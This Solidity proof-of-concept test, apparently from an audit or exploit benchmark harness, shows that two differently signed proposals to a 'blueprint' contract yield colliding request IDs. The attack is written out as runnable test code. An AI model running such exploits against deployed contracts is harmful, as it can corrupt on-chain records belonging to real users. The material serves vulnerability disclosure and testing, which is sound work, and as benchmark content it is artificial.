// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_185_L04_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_specific_timing", 1);

        uint256 pk = 0xA11CE;
        address signer = vm.addr(pk);
        address relayer = address(0xBEEF);

        _victim(signer);
        _attacker(relayer);
        _protocol(address(blueprint));

        bytes32 p1 = bytes32(uint256(0x1001));
        bytes32 p2 = bytes32(uint256(0x1002));
        string memory base64 = "same-base64-proposal";
        string memory url1 = "https://server1.example";
        string memory url2 = "https://server2.example";

        bytes memory sig1 = _signProposal(pk, p1, base64, url1);
        bytes memory sig2 = _signProposal(pk, p2, base64, url2);

        vm.startPrank(relayer);
        bytes32 rid1 = blueprint.createProjectIDAndProposalRequestWithSig(p1, base64, url1, sig1);
        bytes32 rid2 = blueprint.createProjectIDAndProposalRequestWithSig(p2, base64, url2, sig2);
        vm.stopPrank();

        assertEq(rid1, rid2, "requestID collision did not occur");

        (, bytes32 stored1,) = blueprint.getProjectInfo(p1);
        (, bytes32 stored2,) = blueprint.getProjectInfo(p2);
        assertEq(stored1, rid1, "project1 proposal id mismatch");
        assertEq(stored2, rid2, "project2 proposal id mismatch");
        assertEq(blueprint.getLatestProposalRequestID(signer), rid1, "latest proposal id mismatch");
    }

    function _signProposal(
        uint256 pk,
        bytes32 projectId,
        string memory base64,
        string memory url
    ) private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestProposalDigest(projectId, base64, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        return abi.encodePacked(r, s, v);
    }
}
